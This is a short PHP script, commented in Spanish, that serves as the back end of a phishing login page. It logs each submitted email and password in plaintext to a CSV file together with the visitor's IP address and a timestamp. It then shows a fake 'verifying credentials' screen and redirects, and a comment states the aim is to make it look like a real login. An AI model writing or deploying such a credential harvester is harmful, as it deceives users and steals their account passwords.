<?php

// Recibir datos
$correo = $_POST["correo"] ?? "";
$password = $_POST["password"] ?? "";
$ip = $_SERVER["REMOTE_ADDR"];
$fecha = date("Y-m-d H:i:s");

// Validar correo
if(!filter_var($correo, FILTER_VALIDATE_EMAIL)){
  die("❌ Correo no válido. <a href='index.php'>Volver</a>");
}

// Guardar en CSV
$linea = "$fecha,$correo,$password,$ip\n";
file_put_contents("registros.csv", $linea, FILE_APPEND);

// Respuesta realista tipo "sistema"
// (No revelamos registro para que parezca un login real)
echo "
<style>
  body{font-family:Segoe UI; background:#fafafa; padding:40px;}
  .box{background:white; width:420px; margin:auto; padding:30px; 
       border-radius:8px; text-align:center; box-shadow:0 8px 20px rgba(0,0,0,.12);}
  h3{color:#c1121f;}
</style>

<div class='box'>
<h3>Validando credenciales...</h3>
<p>Estamos verificando tu acceso.</p>
<p>Por favor espera un momento.</p>
<meta http-equiv='refresh' content='2;URL=index.php'>
</div>
";
?>
